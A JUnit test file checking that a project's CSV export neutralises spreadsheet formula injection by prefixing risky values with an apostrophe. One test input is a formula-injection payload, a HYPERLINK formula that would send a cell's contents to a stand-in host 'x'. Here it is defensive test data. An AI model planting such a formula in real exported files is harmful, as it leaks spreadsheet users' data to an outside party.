/*
 * Copyright (c) 2026 Yann Blazart, Antoine Sabot-Durand and the Vidocq contributors
 *
 * This program and the accompanying materials are made available under the
 * terms of the Eclipse Public License 2.0 which is available at
 * https://www.eclipse.org/legal/epl-2.0/
 *
 * This Source Code may also be made available under the following Secondary
 * Licenses when the conditions for such availability set forth in the Eclipse
 * Public License, v. 2.0 are satisfied: GNU General Public License, version 2
 * or any later version, which is available at
 * https://www.gnu.org/licenses/old-licenses/gpl-2.0.html
 *
 * It is also made available under the European Union Public Licence v. 1.2,
 * which is available at
 * https://joinup.ec.europa.eu/collection/eupl/eupl-text-eupl-12
 *
 * SPDX-License-Identifier: EPL-2.0 OR EUPL-1.2 OR GPL-2.0-or-later
 */
package io.vidocq.runtime.extensions.jakartaee.web.noether.persistence.dev;

import io.vidocq.runtime.spi.devconsole.PanelAction.ActionResult.Column;
import org.junit.jupiter.api.Test;

import java.math.BigDecimal;
import java.util.Arrays;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;

/** The CSV of the JPQL and Explore exports: RFC 4180, a text a spreadsheet would read as a formula kept as text. */
class CsvTest {

    private static final List<Column> ONE = List.of(new Column("v", "string"));

    /** The single field {@code value} is written as, its line end removed. */
    private static String written(Object value) {
        String body = Csv.write(ONE, List.of(Arrays.asList(value)), Integer.MAX_VALUE).body();
        return body.substring("v\n".length(), body.length() - 1);
    }

    @Test
    void aTextStartingWithAFormulaCharacterGetsAnApostropheFirst() {
        assertEquals("'=1+1", written("=1+1"));
        assertEquals("'+1", written("+1"));
        assertEquals("'-1", written("-1"), "a text, even one that reads as a negative number");
        assertEquals("'@SUM(A1)", written("@SUM(A1)"));
        assertEquals("'\tx", written("\tx"));
        assertEquals("\"'\rx\"", written("\rx"), "a carriage return also quotes the field");
        assertEquals("'＝1+1", written("＝1+1"), "the fullwidth forms too");
        assertEquals("'＋1", written("＋1"));
        assertEquals("'－1", written("－1"));
        assertEquals("'＠x", written("＠x"));
    }

    @Test
    void aFormulaCharacterAfterBlanksControlsOrApostrophesCountsToo() {
        assertEquals("' =1+1", written(" =1+1"));
        assertEquals("'\u0000=1", written("\u0000=1"));
        assertEquals("\"'\n=1\"", written("\n=1"));
        assertEquals("''=1", written("'=1"), "an apostrophe already there is kept: one more is added");
    }

    @Test
    void theQuotingStillAppliesAfterTheApostrophe() {
        assertEquals("\"'=HYPERLINK(\"\"http://x/?d=\"\"&A1,\"\"click\"\")\"",
                written("=HYPERLINK(\"http://x/?d=\"&A1,\"click\")"));
        assertEquals("\"'=a,b\"", written("=a,b"));
        assertEquals("\"'=a\nb\"", written("=a\nb"));
    }

    @Test
    void otherTextNumbersBooleansNullAndTheEmptyTextAreUntouched() {
        assertEquals("a=b", written("a=b"));
        assertEquals("'quoted'", written("'quoted'"));
        assertEquals("  x", written("  x"));
        assertEquals("-5", written(-5));
        assertEquals("-2.50", written(new BigDecimal("-2.50")));
        assertEquals("-1.5", written(-1.5d));
        assertEquals("true", written(true));
        assertEquals("", written(null));
        assertEquals("", written(""));
    }

    @Test
    void aNumberThatIsNoNumberIsWrittenAsText() {
        assertEquals("'-Infinity", written(Double.NEGATIVE_INFINITY));
        assertEquals("'-Infinity", written(Float.NEGATIVE_INFINITY));
        assertEquals("Infinity", written(Double.POSITIVE_INFINITY));
        assertEquals("NaN", written(Float.NaN));
    }

    @Test
    void theHeaderIsWrittenTheSameWay() {
        Csv.Written csv = Csv.write(List.of(new Column("=x", "string"), new Column("n", "integer")),
                List.of(List.of("-a", -3)), Integer.MAX_VALUE);

        assertEquals("'=x,n\n'-a,-3\n", csv.body());
        assertEquals(1, csv.rows());
    }
}
